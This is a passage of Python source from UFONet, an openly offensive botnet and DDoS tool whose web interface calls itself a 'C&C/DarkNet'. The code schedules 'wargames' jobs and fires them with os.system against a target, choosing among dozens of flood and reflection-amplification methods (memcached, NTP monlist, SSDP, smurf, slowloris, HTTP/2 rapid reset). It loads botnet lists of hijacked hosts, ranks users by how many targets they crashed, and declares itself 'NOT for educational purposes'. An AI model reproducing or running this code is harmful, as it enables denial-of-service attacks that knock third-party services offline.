                    self.supply_memcached = data.get("memcached", 0)
                    self.supply_chargen = data.get("chargen", 0)
                    self.supply_cldap = data.get("cldap", 0)
                    self.supply_ssdp = data.get("ssdp", 0)
                    self.supply_qotd = data.get("qotd", 0)
                    self.supply_tftp = data.get("tftp", 0)
                    self.supply_wsdisco = data.get("wsdisco", 0)
                    self.supply_coap = data.get("coap", 0)
                    self.supply_mssql = data.get("mssql", 0)
                    self.supply_arms = data.get("arms", 0)
                    self.supply_plex = data.get("plex", 0)
                    self.supply_netbios = data.get("netbios", 0)
                    self.supply_ripv1 = data.get("ripv1", 0)
                    self.supply_middlebox = data.get("middlebox", 0)
                    self.supply_rapidreset = data.get("rapidreset", 0)
                    self.supply_slowread = data.get("slowread", 0)
                    self.supply_goldeneye = data.get("goldeneye", 0)
                    self.supply_finflood = data.get("finflood", 0)
                    job_estimated_dec = strftime("%d-%m-%Y %H:%M:%S", job_estimated_dec)
                    print("[Info] [Wargames] Time is over: [" + str(job_estimated_dec) + "] -> Engaging target: " + str(job_target_dec))
                    cmd = ""
                    nonroot_cmd = python_version + " -i ufonet -a "+str(job_target_dec)+" -r "+str(self.supply_botnet)+" "
                    root_cmd = "sudo "+ python_version+" -i ufonet -a "+str(job_target_dec)+" -r "+str(self.supply_botnet)+" "
                    if int(self.supply_fraggle) > 0:
                        cmd += "--fraggle " +str(self.supply_fraggle)+ " "
                        flag_fraggle = True
                    if int(self.supply_sniper) > 0:
                        cmd += "--sniper " +str(self.supply_sniper)+ " "
                        flag_sniper = True
                    if int(self.supply_ufoack) > 0:
                        cmd += "--ufoack " +str(self.supply_ufoack)+ " "
                        flag_ufoack = True
                    if int(self.supply_uforst) > 0:
                        cmd += "--uforst " +str(self.supply_uforst)+ " "
                        flag_uforst = True
                    if int(self.supply_droper) > 0:
                        cmd += "--droper " +str(self.supply_droper)+ " "
                        flag_droper = True
                    if int(self.supply_overlap) > 0:
                        cmd += "--overlap " +str(self.supply_overlap)+ " "
                        flag_overlap = True
                    if int(self.supply_pinger) > 0:
                        cmd += "--pinger " +str(self.supply_pinger)+ " "
                        flag_pinger = True
                    if int(self.supply_ufoudp) > 0:
                        cmd += "--ufoudp " +str(self.supply_ufoudp)+ " "
                        flag_ufoudp = True
                    if int(self.supply_monlist) > 0: 
                        cmd += "--monlist " +str(self.supply_monlist)+ " "
                        flag_monlist = True
                    if int(self.supply_tachyon) > 0: 
                        cmd += "--tachyon " +str(self.supply_tachyon)+ " "
                        flag_tachyon = True
                    if int(self.supply_nuke) > 0: 
                        cmd += "--nuke " +str(self.supply_nuke)+ " "
                        flag_nuke = True
                    if int(self.supply_xmas) > 0: 
                        cmd += "--xmas " +str(self.supply_xmas)+ " "
                        flag_xmas = True
                    if int(self.supply_smurf) > 0:
                        cmd += "--smurf " +str(self.supply_smurf)+ " "
                        flag_smurf = True
                    if int(self.supply_spray) > 0:
                        cmd += "--spray " +str(self.supply_spray)+ " "
                        flag_spray = True
                    if int(self.supply_ufosyn) > 0:
                        cmd += "--ufosyn " +str(self.supply_ufosyn)+ " "
                        flag_ufosyn = True
                    if int(self.supply_loris) > 0:
                        cmd += "--loris " +str(self.supply_loris)+ " "
                    if int(self.supply_loic) > 0:
                        cmd += "--loic " +str(self.supply_loic)+ " "
                    if int(self.supply_memcached) > 0:
                        cmd += "--memcached " +str(self.supply_memcached)+ " "
                    if int(self.supply_chargen) > 0:
                        cmd += "--chargen " +str(self.supply_chargen)+ " "
                    if int(self.supply_cldap) > 0:
                        cmd += "--cldap " +str(self.supply_cldap)+ " "
                    if int(self.supply_ssdp) > 0:
                        cmd += "--ssdp " +str(self.supply_ssdp)+ " "
                    if int(self.supply_qotd) > 0:
                        cmd += "--qotd " +str(self.supply_qotd)+ " "
                    if int(self.supply_tftp) > 0:
                        cmd += "--tftp " +str(self.supply_tftp)+ " "
                    if int(self.supply_wsdisco) > 0:
                        cmd += "--wsdisco " +str(self.supply_wsdisco)+ " "
                    if int(self.supply_coap) > 0:
                        cmd += "--coap " +str(self.supply_coap)+ " "
                    if int(self.supply_mssql) > 0:
                        cmd += "--mssql " +str(self.supply_mssql)+ " "
                    if int(self.supply_arms) > 0:
                        cmd += "--arms " +str(self.supply_arms)+ " "
                    if int(self.supply_plex) > 0:
                        cmd += "--plex " +str(self.supply_plex)+ " "
                    if int(self.supply_netbios) > 0:
                        cmd += "--netbios " +str(self.supply_netbios)+ " "
                    if int(self.supply_ripv1) > 0:
                        cmd += "--ripv1 " +str(self.supply_ripv1)+ " "
                    if int(self.supply_middlebox) > 0:
                        cmd += "--middlebox " +str(self.supply_middlebox)+ " "
                    if int(self.supply_rapidreset) > 0:
                        cmd += "--rapidreset " +str(self.supply_rapidreset)+ " "
                    if int(self.supply_slowread) > 0:
                        cmd += "--slowread " +str(self.supply_slowread)+ " "
                    if int(self.supply_goldeneye) > 0:
                        cmd += "--goldeneye " +str(self.supply_goldeneye)+ " "
                    if int(self.supply_finflood) > 0:
                        cmd += "--finflood " +str(self.supply_finflood)+ " "
                    if not flag_fraggle and not flag_sniper and not flag_ufoack and not flag_uforst and not flag_droper and not flag_overlap and not flag_pinger and not flag_ufoudp and not flag_monlist and not flag_tachyon and not flag_nuke and not flag_xmas and not flag_smurf and not flag_spray and not flag_ufosyn:
                        cmd = nonroot_cmd + cmd # non root required (LOIC, LORIS)
                    if flag_ufosyn == True or flag_spray == True or flag_smurf == True or flag_xmas == True or flag_nuke == True or flag_tachyon == True or flag_monlist == True or flag_fraggle == True or flag_sniper == True or flag_ufoack == True or flag_uforst == True or flag_droper == True or flag_overlap == True or flag_pinger == True or flag_ufoudp == True:
                        cmd = root_cmd + cmd # root required (UFOSYN, SPRAY, SMURF, XMAS, NUKE, TACHYON, MONLIST, FRAGGLE, SNIPER, UFOACK, UFORST, DROPER, OVERLAP, PINGER, UFOUDP)            
                    runcmd = cmd + " "
                    runcmd = runcmd + "--force-yes &" # no raw_input allowed on webgui (+run it as daemon!)
                    print("[Info] [Wargames] Running command:", runcmd, "\n")
                    os.system(runcmd) # launch it!
                    if "!!!" in job: # remove it from queue (unjob)
                        f = open(self.wargames_file, "r")
                        ls = f.readlines()
                        f.close()
                        f = open(self.wargames_file, "w")
                        for l in ls:
                            if str(l) != str(job):
                                f.write(l)
                            else:
                                job = re.sub('[!!!]', '', job)
                                f.write(job)
                        f.close()

    def extract_ranking_table(self):
        f = open(self.grid_file,"r") # ranking data extracted from grid.txt
        ls = f.readlines()
        f.close()
        if not ls: # not data on grid.txt
            return
        ranking_items={}
        ranking_key = crypto_key
        nodec_text = "Anonymous"
        nodec_num = 0
        self.ranking_grid_total = 0
        try:
            for j in ls:
                if grid_msg_sep in j:
                    self.ranking_grid_total = self.ranking_grid_total + 1
                    m = j.split(grid_msg_sep)
                    ranking_nickname = m[0] # nickname
                    self.decrypt(ranking_key, ranking_nickname)
                    if self.decryptedtext:
                        ranking_nickname = str(self.decryptedtext)
                    else:
                        ranking_nickname = nodec_text
                    if ranking_nickname == "Anonymous":
                        ranking_nickname = ranking_nickname + str(self.ranking_grid_total*3) # add pseudo-rand as end to evade similars
                    self.decryptedtext = "" # clean decryptedtext buffer
                    ranking_ranking = m[1] # ranking
                    self.decrypt(ranking_key, ranking_ranking)
                    if self.decryptedtext:
                        try:
                            ranking_ranking = int(self.decryptedtext)
                        except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                            ranking_ranking = nodec_num
                    else:
                        ranking_ranking = nodec_num
                ranking_items[ranking_nickname] = ranking_ranking
        except (ValueError, IndexError, KeyError, AttributeError, TypeError):
            ranking_nickname = "Anonymous"
            ranking_ranking = 0
            ranking_items[ranking_nickname] = ranking_ranking
        self.top_rookie = []
        self.top_mercenary = []
        self.top_bandit = []
        self.top_ufommander = []
        self.top_ufoleet = []
        for k, v in ranking_items.items():
            if v == 0: # not any data (or decryption allowed) on grid so discard
                pass
            if v == 1: # add this player as a rookie
                self.ranking_grid_rookie = self.ranking_grid_rookie + 1
                self.top_rookie.append(k)
            elif v == 2: # add this player as a mercenary
                self.ranking_grid_mercenary = self.ranking_grid_mercenary + 1
                self.top_mercenary.append(k)
            elif v == 3: # add this player as a bandit
                self.ranking_grid_bandit = self.ranking_grid_bandit + 1
                self.top_bandit.append(k)
            elif v == 4: # add this player as a ufommander
                self.ranking_grid_ufommander = self.ranking_grid_ufommander + 1
                self.top_ufommander.append(k)
            elif v == 5: # add this player as a ufoleet
                self.ranking_grid_ufoleet = self.ranking_grid_ufoleet + 1
                self.top_ufoleet.append(k)
            else: # add this player as unknown
                self.ranking_grid_unknown = self.ranking_grid_unknown + 1
        top5 = sorted(ranking_items, key=ranking_items.get, reverse=True)[:5]
        for p in top5: # extract best players
            if self.ranking_top5_player1 == "Anonymous":
                 self.ranking_top5_player1 = p
            elif self.ranking_top5_player2 == "Anonymous":
                 self.ranking_top5_player2 = p
            elif self.ranking_top5_player3 == "Anonymous":
                 self.ranking_top5_player3 = p
            elif self.ranking_top5_player4 == "Anonymous":
                 self.ranking_top5_player4 = p
            elif self.ranking_top5_player5 == "Anonymous":
                 self.ranking_top5_player5 = p
        if self.ranking == "Rookie":
            shuffle(self.top_rookie) # shuffle for different results
            top3 = self.top_rookie[:3]
        elif self.ranking == "Mercenary":
            shuffle(self.top_mercenary)
            top3 = self.top_mercenary[:3]
        elif self.ranking == "Bandit":
            shuffle(self.top_bandit)
            top3 = self.top_bandit[:3]
        elif self.ranking == "UFOmmander!":
            shuffle(self.top_ufommander)
            top3 = self.top_ufommander[:3]
        elif self.ranking == "UFOl33t!":
            shuffle(self.top_ufoleet)
            top3 = self.top_ufoleet[:3]
        for p in top3: # extract similar player 
            if self.ranking_similar_player1 == "Anonymous":
                self.ranking_similar_player1 = p
            elif self.ranking_similar_player2 == "Anonymous":
                self.ranking_similar_player2 = p
            elif self.ranking_similar_player3 == "Anonymous":
                self.ranking_similar_player3 = p
        top1 = sorted(ranking_items, key=ranking_items.get, reverse=True)
        shuffle(top1) # shuffle for different results
        top1 = random.choice(top1).strip() # extract random player 
        self.ranking_top1_player1 = top1      
           
    def __init__(self):
        self.crypto_key = crypto_key # set default symmetric crypto key
        self.agents_file = 'core/txt/user-agents.txt' # set source path to retrieve user-agents
        self.board_file = 'data/board.txt' # set source path to retrieve board warning message
        self.grid_file = 'data/grid.txt' # set source path to retrieve grid
        self.board_warning = "" # set initial (str) board warning message
        self.wargames_file = 'data/wargames.txt' # set source path to retrieve wargames
        self.links_file = 'data/links.txt' # set source path to retrieve links
        self.streams_file = 'data/streams.txt' # set source path to retrieve streams
        self.games_file = 'data/games.txt' # set source path to retrieve games
        self.globalnet_file = 'data/globalnet.txt' # set source path to retrieve Global.Net
        self.zombies_file = "botnet/zombies.txt" # set source path to retrieve 'zombies'
        self.aliens_file = "botnet/aliens.txt" # set source path to retrieve 'aliens'
        self.droids_file = "botnet/droids.txt" # set source path to retrieve 'droids'
        self.ucavs_file = "botnet/ucavs.txt" # set source path to retrieve 'ucavs'
        self.rpcs_file = "botnet/rpcs.txt" # set source path to retrieve 'rpcs'
        self.ntps_file = "botnet/ntp.txt" # set source path to retrieve 'ntps'
        self.dnss_file = "botnet/dns.txt" # set source path to retrieve 'dns'
        self.snmps_file = "botnet/snmp.txt" # set source path to retrieve 'snmps'
        self.release_date_file = "docs/release.date" # set source path to retrieve release date
        self.news = "data/news.txt" # set source path to retrieve server news
        self.tv = "data/tv.txt" # set source path to retrieve server tv
        self.missions = "data/missions.txt" # set source path to retrieve server missions
        self.mothership_webcfg_file = 'core/json/webcfg.json' # set source for mothership webcfg
        self.mothership_stats_file = 'core/json/stats.json' # set source for mothership stats
        self.mothership_boardcfg_file = 'core/json/boardcfg.json' # set source for mothership boardcfg
        self.mothership_gridcfg_file = 'core/json/gridcfg.json' # set source for mothership gridcfg
        self.mothership_supplycfg_file = 'core/json/supplycfg.json' # set source for mothership supplyscfg
        self.mothership_model_file = 'core/txt/model.txt' # set source for mothership model
        f = open(self.mothership_model_file) # extract mothership model
        self.mothership_model = f.read()
        f.close()
        self.faq_file = 'docs/FAQ.html' # set source for FAQ
        f = open(self.faq_file) # extract FAQ text
        self.faq_text = f.read()
        f.close()
        self.author_file = 'docs/AUTHOR' # set source for AUTHOR
        f = open(self.author_file) # extract AUTHOR text
        self.author_text = f.read()
        f.close()
        self.shop_file = 'docs/SHOP' # set source for SHOP
        f = open(self.shop_file) # extract SHOP text
        self.shop_text = f.read()
        f.close()
        self.ranking = "Rookie Star" # set starting rank
        self.decryptedtext = "" # set buffer for decryption
        self.encryptedtext = "" # set buffer for encryption
        self.blackholes = "data/nodes.txt" # set source path to retrieve server [Community] blackholes (nodes)
        self.blackhole = default_blackhole # set default blackhole
        self.blackholes_status = "Not connected!" # set default status for blackholes
        self.blackholes_status_color = "red" # set default status color for blackholes
        self.referer = 'http://127.0.0.1/'
        self.mothershipname = "core/txt/shipname.txt"
        self.ufonet_logo_img = open("core/images/ufonet-logo.txt").read()
        self.mothership_img = open("core/images/mothership.txt").read()
        self.commander_img = open("core/images/commander.txt").read()
        self.board_img = open("core/images/board.txt").read()
        self.aliens_img = open("core/images/aliens.txt").read()
        self.alien1_img = open("core/images/aliens/alien1.txt").read()
        self.alien2_img = open("core/images/aliens/alien2.txt").read()
        self.alien3_img = open("core/images/aliens/alien3.txt").read()
        self.alien4_img = open("core/images/aliens/alien4.txt").read()
        self.alien5_img = open("core/images/aliens/alien5.txt").read()
        self.alien6_img = open("core/images/aliens/alien6.txt").read()
        self.alien7_img = open("core/images/aliens/alien7.txt").read()
        self.alien8_img = open("core/images/aliens/alien8.txt").read()
        self.alien9_img = open("core/images/aliens/alien9.txt").read()
        self.alien10_img = open("core/images/aliens/alien10.txt").read()
        self.alien11_img = open("core/images/aliens/alien11.txt").read()
        self.alien12_img = open("core/images/aliens/alien12.txt").read()
        self.alien13_img = open("core/images/aliens/alien13.txt").read()
        self.ranking_grid_total = 0
        self.ranking_grid_rookie = 0
        self.ranking_grid_mercenary = 0
        self.ranking_grid_bandit = 0
        self.ranking_grid_ufommander = 0
        self.ranking_grid_ufoleet = 0
        self.ranking_grid_unknown = 0
        self.ranking_top5_player1 = "Anonymous"
        self.ranking_top5_player2 = "Anonymous"
        self.ranking_top5_player3 = "Anonymous"
        self.ranking_top5_player4 = "Anonymous"
        self.ranking_top5_player5 = "Anonymous"
        self.ranking_similar_player1 = "Anonymous"
        self.ranking_similar_player2 = "Anonymous"
        self.ranking_similar_player3 = "Anonymous"
        self.ranking_top1_player1 = "Anonymous"
        f = open(self.mothershipname) # extract ship name
        self.mothership_id = f.read()
        self.mothership_id = self.mothership_id[:25] # truncating anti-formats ;-)
        f.close()
        f = open(self.release_date_file) # extract release creation datetime
        self.release_date = f.read()
        f.close()
        f = open(self.blackholes) # double extract blackholes (nodes.txt)
        self.blackholes_text = f.read()
        f.close()
        f = open(self.blackholes)
        self.blackholes_block = f.readlines()
        f.close()
        self.list_blackholes = []
        for b in self.blackholes_block:
            self.list_blackholes.append(b)
        self.blackholes_datetime = time.ctime(os.path.getctime('data/nodes.txt')) # extract nodes datetime
        if self.blackholes_datetime == self.release_date_file: # never connected to feeds
            self.blackholes_status_color = "red" # set status color for blackholes to 'red'
        else:
            self.blackholes_status_color = "green" # set status color for blackholes to 'green'
        f = open(self.news) # double extract news
        self.news_text = f.read()
        f.close()
        f = open(self.news)
        self.news_block = f.readlines()
        f.close()
        self.list_news = []
        for n in self.news_block:
            self.list_news.append(n)
        self.news_datetime = time.ctime(os.path.getctime('data/news.txt')) # extract news.txt datetime
        if self.news_datetime == self.release_date_file: # never connected to feeds
            self.news_status_color = "red" # set status color for news to 'red'
        else:
            self.news_status_color = "green" # set status color for news to 'green'
        f = open(self.tv) # double extract tv
        self.tv_text = f.read()
        f.close()
        f = open(self.tv)
        self.tv_block = f.readlines()
        f.close()
        self.list_tv = []
        for n in self.tv_block:
            self.list_tv.append(n)
        self.tv_datetime = time.ctime(os.path.getctime('data/tv.txt')) # extract tv.txt datetime
        if self.tv_datetime == self.release_date_file: # never connected to feeds
            self.tv_status_color = "red" # set status color for tv to 'red'
        else:
            self.tv_status_color = "green" # set status color for tv to 'green'
        f = open(self.board_file) # double extract board
        self.moderator_text = f.read()
        f.close()
        f = open(self.board_file)
        self.moderator_block = f.readlines()
        f.close()
        self.list_moderator = []
        for n in self.moderator_block:
            self.list_moderator.append(n) 
        f = open(self.grid_file) # double grid board
        self.grid_text = f.read()
        self.ranking_text = f.read() # ranking data is extracted from grid
        f.close()
        f = open(self.grid_file)
        self.grid_block = f.readlines()
        f.close()
        self.list_grid = []
        for n in self.grid_block:
            self.list_grid.append(n)
        self.ranking_datetime = time.ctime(os.path.getctime('data/grid.txt')) # extract grid.txt datetime for ranking calcs
        if self.ranking_datetime == self.release_date_file: # never connected to feeds
            self.ranking_status_color = "red" # set status color for ranking to 'red'
        else:
            self.ranking_status_color = "green" # set status color for ranking to 'green'
        f = open(self.wargames_file) # double wargames board
        self.wargames_text = f.read()
        f.close()
        f = open(self.wargames_file)
        self.wargames_block = f.readlines()
        f.close()
        self.list_wargames = []
        for n in self.wargames_block:
            self.list_wargames.append(n)
        f = open(self.links_file) # double links extraction
        self.links_text = f.read()
        f.close()
        f = open(self.links_file)
        self.links_block = f.readlines()
        f.close()
        self.list_links = []
        for n in self.links_block:
            self.list_links.append(n)
        f = open(self.globalnet_file) # double globalnet extraction
        self.globalnet_text = f.read()
        f.close()
        f = open(self.globalnet_file)
        self.globalnet_block = f.readlines()
        f.close()
        self.list_globalnet = []
        for n in self.globalnet_block:
            self.list_globalnet.append(n)
        f = open(self.streams_file) # double streams extraction
        self.streams_text = f.read()
        f.close()
        f = open(self.streams_file)
        self.streams_block = f.readlines()
        f.close()
        self.list_streams = []
        for n in self.streams_block:
            self.list_streams.append(n)
        f = open(self.missions) # double extract missions
        self.missions_text = f.read()
        f.close()
        f = open(self.missions)
        self.missions_block = f.readlines()
        f.close()
        self.list_missions = []
        for m in self.missions_block:
            self.list_missions.append(m)
        self.missions_datetime = time.ctime(os.path.getctime('data/missions.txt')) # extract missions.txt datetime
        if self.missions_datetime == self.release_date_file: # never connected to feeds
            self.missions_status_color = "red" # set status color for missions to 'red'
        else:
            self.missions_status_color = "green" # set status color for missions to 'green'
        stats_json_file = open(self.mothership_stats_file, "r") # extract mothership stats
        data = json.load(stats_json_file)
        stats_json_file.close()
        self.abductor = Abductor(self) # call abductor for data size conversor
        self.aflying = data["flying"]
        self.ascanner = data["scanner"]
        self.atransferred = data["transferred"]
        self.amax_chargo = data["max_chargo"]
        self.amissions = data["missions"]
        self.acompleted = data["completed"]
        self.aloic = data["loic"]
        self.aloris = data["loris"]
        self.aufosyn = data["ufosyn"]
        self.aspray = data["spray"]
        self.asmurf = data["smurf"]
        self.axmas = data["xmas"]
        self.anuke = data["nuke"]
        self.atachyon = data["tachyon"]
        self.amonlist = data["monlist"]
        self.afraggle = data["fraggle"]
        self.asniper = data["sniper"]
        self.aufoack = data["ufoack"]
        self.auforst = data["uforst"]
        self.adroper = data["droper"]
        self.aoverlap = data["overlap"]
        self.apinger = data["pinger"]
        self.aufoudp = data["ufoudp"]
        self.amemcached = data.get("memcached", 0)
        self.achargen = data.get("chargen", 0)
        self.acldap = data.get("cldap", 0)
        self.assdp = data.get("ssdp", 0)
        self.aqotd = data.get("qotd", 0)
        self.atftp = data.get("tftp", 0)
        self.awsdisco = data.get("wsdisco", 0)
        self.acoap = data.get("coap", 0)
        self.amssql = data.get("mssql", 0)
        self.aarms = data.get("arms", 0)
        self.aplex = data.get("plex", 0)
        self.anetbios = data.get("netbios", 0)
        self.aripv1 = data.get("ripv1", 0)
        self.amiddlebox = data.get("middlebox", 0)
        self.arapidreset = data.get("rapidreset", 0)
        self.aslowread = data.get("slowread", 0)
        self.agoldeneye = data.get("goldeneye", 0)
        self.afinflood = data.get("finflood", 0)
        self.tcrashed = data["crashed"]
        if int(self.acompleted) > 0: # check for attacks completed
            self.mothership_acc = Decimal((int(self.tcrashed) * 100) / int(self.acompleted)) # decimal rate: crashed*100/completed
        else:
            self.mothership_acc = 100 # WarGames: "the only way to win in Nuclear War is not to play"
        if int(self.acompleted) < 5: # generating motherships commander ranks by rpg/experiences
            self.ranking = "Rookie"
        elif int(self.acompleted) > 4 and int(self.tcrashed) < 1: # add first ranking step on 5 complete attacks
            self.ranking = "Mercenary"
        elif int(self.tcrashed) > 0 and int(self.tcrashed) < 2: # second ranking step with almost 1 crashed
            self.ranking = "Bandit"
        elif int (self.acompleted) < 50 and int(self.tcrashed) > 4: # third ranking value is only for real "crashers" ;-)
            self.ranking = "UFOmmander!"
        elif int(self.acompleted) > 49 and int(self.tcrashed) > 4: # this people is trying to build a Global Federated Network >-)
            self.ranking = "UFOl33t!"
        f = open(self.zombies_file)
        self.zombies = f.readlines()
        self.zombies = [zombie.replace('\n', '') for zombie in self.zombies]
        self.list_zombies = []
        for zombie in self.zombies:
            t = urlparse(zombie)
            name_zombie = t.netloc
            if "www." in name_zombie:
                name_zombie = name_zombie.replace("www.","")
            self.list_zombies.append(name_zombie)
        self.num_zombies = str(len(self.zombies))
        f.close()
        f = open(self.aliens_file)
        self.aliens = f.readlines()
        self.aliens = [alien.replace('\n', '') for alien in self.aliens]
        self.list_aliens = []
        for alien in self.aliens:
            t = urlparse(alien)
            name_alien = t.netloc
            if "www." in name_alien:
                name_alien = name_alien.replace("www.","")
            self.list_aliens.append(name_alien)
        self.num_aliens = str(len(self.aliens))
        f.close()
        f = open(self.droids_file)
        self.droids = f.readlines()
        self.droids = [droid.replace('\n', '') for droid in self.droids]
        self.list_droids = []
        for droid in self.droids:
            t = urlparse(droid)
            name_droid = t.netloc
            if "www." in name_droid:
                name_droid = name_droid.replace("www.","")
            self.list_droids.append(name_droid)
        self.num_droids = str(len(self.droids))
        f.close()
        f = open(self.ucavs_file)
        self.ucavs = f.readlines()
        self.ucavs = [ucav.replace('\n', '') for ucav in self.ucavs]
        self.list_ucavs = []
        for ucav in self.ucavs:
            t = urlparse(ucav)
            name_ucav = t.netloc
            if "www." in name_ucav:
                name_ucav = name_ucav.replace("www.","")
            self.list_ucavs.append(name_ucav)
        self.num_ucavs = str(len(self.ucavs))
        f.close()
        f = open(self.rpcs_file)
        self.rpcs = f.readlines()
        self.rpcs = [rpc.replace('\n', '') for rpc in self.rpcs]
        self.list_rpcs = []
        for rpc in self.rpcs:
            t = urlparse(rpc)
            name_rpc = t.netloc
            if "www." in name_rpc:
                name_rpc = name_rpc.replace("www.","")
            self.list_rpcs.append(name_rpc)
        self.num_rpcs = str(len(self.rpcs))
        f.close()
        f = open(self.ntps_file)
        self.ntps = f.readlines()
        self.ntps = [ntp.replace('\n', '') for ntp in self.ntps]
        self.list_ntps = []
        for ntp in self.ntps:
            t = urlparse(ntp)
            name_ntp = t.netloc
            if "www." in name_ntp:
                name_ntp = name_ntp.replace("www.","")
            self.list_ntps.append(name_ntp)
        self.num_ntps = str(len(self.ntps))
        f.close()
        f = open(self.dnss_file)
        self.dnss = f.readlines()
        self.dnss = [dns.replace('\n', '') for dns in self.dnss]
        self.list_dnss = []
        for dns in self.dnss:
            t = urlparse(dns)
            name_dns = t.netloc
            if "www." in name_dns:
                name_dns = name_dns.replace("www.","")
            self.list_dnss.append(name_dns)
        self.num_dnss = str(len(self.dnss))
        f.close()
        f = open(self.snmps_file)
        self.snmps = f.readlines()
        self.snmps = [snmp.replace('\n', '') for snmp in self.snmps]
        self.list_snmps = []
        for snmp in self.snmps:
            t = urlparse(snmp)
            name_snmp = t.netloc
            if "www." in name_snmp:
                name_snmp = name_snmp.replace("www.","")
            self.list_snmps.append(name_snmp)
        self.num_snmps = str(len(self.snmps))
        f.close()
        self.list_zombies = [n or self.zombies[i].strip() for i, n in enumerate(self.list_zombies)]
        self.list_aliens = [n or self.aliens[i].strip() for i, n in enumerate(self.list_aliens)]
        self.list_droids = [n or self.droids[i].strip() for i, n in enumerate(self.list_droids)]
        self.list_ucavs = [n or self.ucavs[i].strip() for i, n in enumerate(self.list_ucavs)]
        self.list_rpcs = [n or self.rpcs[i].strip() for i, n in enumerate(self.list_rpcs)]
        self.list_ntps = [n or self.ntps[i].strip() for i, n in enumerate(self.list_ntps)]
        self.list_dnss = [n or self.dnss[i].strip() for i, n in enumerate(self.list_dnss)]
        self.list_snmps = [n or self.snmps[i].strip() for i, n in enumerate(self.list_snmps)]
        def _wrap(value):
            v = value.strip()
            if not v:
                return v
            href = v if v.startswith(('http://', 'https://')) else 'http://' + v
            return '<a href="' + href + '" target="_blank">' + v + '</a>'
        self.zombies = [_wrap(x) for x in self.zombies]
        self.aliens = [_wrap(x) for x in self.aliens]
        self.droids = [_wrap(x) for x in self.droids]
        self.ucavs = [_wrap(x) for x in self.ucavs]
        self.rpcs = [_wrap(x) for x in self.rpcs]
        self.ntps = [_wrap(x) for x in self.ntps]
        self.dnss = [_wrap(x) for x in self.dnss]
        self.snmps = [_wrap(x) for x in self.snmps]
        self.total_botnet = str(int(self.num_zombies) + int(self.num_aliens) + int(self.num_droids) + int(self.num_ucavs) + int(self.num_rpcs) + int(self.num_ntps) + int(self.num_dnss) + int(self.num_snmps))
        f = open(self.wargames_file, "r")
        ls = f.readlines()
        f.close()
        self.supply_wargames = 0
        self.wargames_engage_list = []
        for l in ls:
            if "!!!" in l:
                self.wargames_engage_list.append(l)
                self.supply_wargames = self.supply_wargames + 1
        if self.supply_wargames > 0:
            self.current_tasks = ' - Jobs: <a href="/wargames" target="_blank">' + str(self.supply_wargames) + '</a>'
            self.wargames_engage_routine(self.wargames_engage_list) # threaded jobs engage routine
        else:
            self.current_tasks = ' - Jobs: <a href="/wargames" target="_blank">0</a>'
        self.options = UFONetOptions()
        self.pages = {}
        self.pages["/header"] = """<!DOCTYPE html><html>
<head>
<link rel="shortcut icon" type="image/x-icon" href="favicon" />
<meta name="author" content="psy">
<meta name="robots" content="noindex, nofollow">
<meta http-equiv="content-type" content="text/xml; charset=utf-8" /> 
<title>UFONet - [ C&C/DarkNet ]</title>
<script language="javascript" src="/lib.js"></script>
<script language="javascript" src="js/stars.js"></script>
<style>
body{font-size:15px}a,a:hover{outline:none;color:red;font-size:14px;font-weight:700}nav ul ul{display:none}nav ul li:hover > ul{display:block}nav ul{list-style:none;position:relative;display:inline-table}nav ul:after{content:"";clear:both;display:block}nav ul li{font-size:12px}nav ul li a{display:block;padding:2px 3px}html,body{height:100%}ul,li{margin:0;padding:0}.ringMenu{width:100px;margin:80px auto}.ringMenu ul{list-style:none;position:relative;width:100px;color:#fff}.ringMenu ul a{color:#fff}.ringMenu ul li{-webkit-transition:all .3s ease-in-out;-moz-transition:all .3s ease-in-out;-o-transition:all .3s ease-in-out;transition:all .3s ease-in-out}.ringMenu ul li a{display:block;width:100px;height:100px;background:rgba(50,50,50,0.7);text-align:center;line-height:100px;-webkit-border-radius:50px;-moz-border-radius:50px;border-radius:50px}.ringMenu ul li a:hover{background:rgba(230,150,20,0.7)}.ringMenu ul li:not(.main){-webkit-transform:rotate(-180deg) scale(0);-moz-transform:rotate(-180deg) scale(0);-o-transform:rotate(-180deg) scale(0);transform:rotate(-180deg) scale(0);opacity:0}.ringMenu:hover ul li{-webkit-transform:rotate(0) scale(1);-moz-transform:rotate(0) scale(1);-o-transform:rotate(0) scale(1);transform:rotate(0) scale(1);opacity:1}.ringMenu ul li.top{-webkit-transform-origin:50% 152px;-moz-transform-origin:50% 152px;-o-transform-origin:50% 152px;transform-origin:50% 152px;position:absolute;top:-102px;left:0}.ringMenu ul li.bottom{-webkit-transform-origin:50% -52px;-moz-transform-origin:50% -52px;-o-transform-origin:50% -52px;transform-origin:50% -52px;position:absolute;bottom:-102px;left:0}.ringMenu ul li.right{-webkit-transform-origin:-52px 50%;-moz-transform-origin:-52px 50%;-o-transform-origin:-52px 50%;transform-origin:-52px 50%;position:absolute;top:0;right:-102px}.ringMenu ul li.left{-webkit-transform-origin:152px 50%;-moz-transform-origin:152px 50%;-o-transform-origin:152px 50%;transform-origin:152px 50%;position:absolute;top:0;left:-102px}textarea{padding:30px 0}
</style>"""
        self.pages["/footer"] = """</center></body>
</html>
"""
        self.pages["/"] = self.pages["/header"] + """<script language="javascript">
      function Start() {
        var win_start = window.open("gui","_parent","fullscreen=yes, titlebar=yes, top=180, left=320, width=640, height=460, resizable=yes", false);
      }
</script>
<script type="text/javascript">
var text="REMEMBER -> This code is NOT for educational purposes!";
var delay=1;
var currentChar=1;
var destination="tt";
function type()
{
  if (document.getElementById)
  {
    var dest=document.getElementById(destination);
    if (dest)
    {
      dest.innerHTML=text.substr(0, currentChar);
      currentChar++
      if (currentChar>text.length)
      {
        currentChar=1;
        setTimeout("type()", 5000);
      }
      else
      {
        setTimeout("type()", delay);
      }
    }
  }
}
function startTyping(textParam, delayParam, destinationParam)
{
  text=textParam;
  delay=delayParam;
  currentChar=1;
  destination=destinationParam;
  type();
}
</script>
  <link rel="stylesheet" href="/js/ufo-cloud.css" />
</head>
<body bgcolor="black" text="yellow" style="font-family:Â Courier, 'Courier New', monospace;" onload="start()" onresize="resize()" onorientationchange="resize()" onmousedown="context.fillStyle='rgba(0,0,0,'+opacity+')'" onmouseup="context.fillStyle='rgb(0,0,0)'">
<canvas id="starfield" style="z-index:-1; background-color:#000000; position:fixed; top:0; left:0;"></canvas>
<center><br><br><br><br>
<table><tr>
<td>
<div class="ufo-cloud">
        <ul>
            <li><a href="javascript:alert('Let them hate so long as they fear...');"><span></span>'oderint dum metuant'</a></li>
            <li><a href="javascript:alert('In order to achieve what has been undertaken...');"><span></span>'ad susceptum perficiendum'</a></li>
            <li><a href="javascript:alert('Out of order, comes chaos...');"><span></span>'chao ab ordo'</a></li>
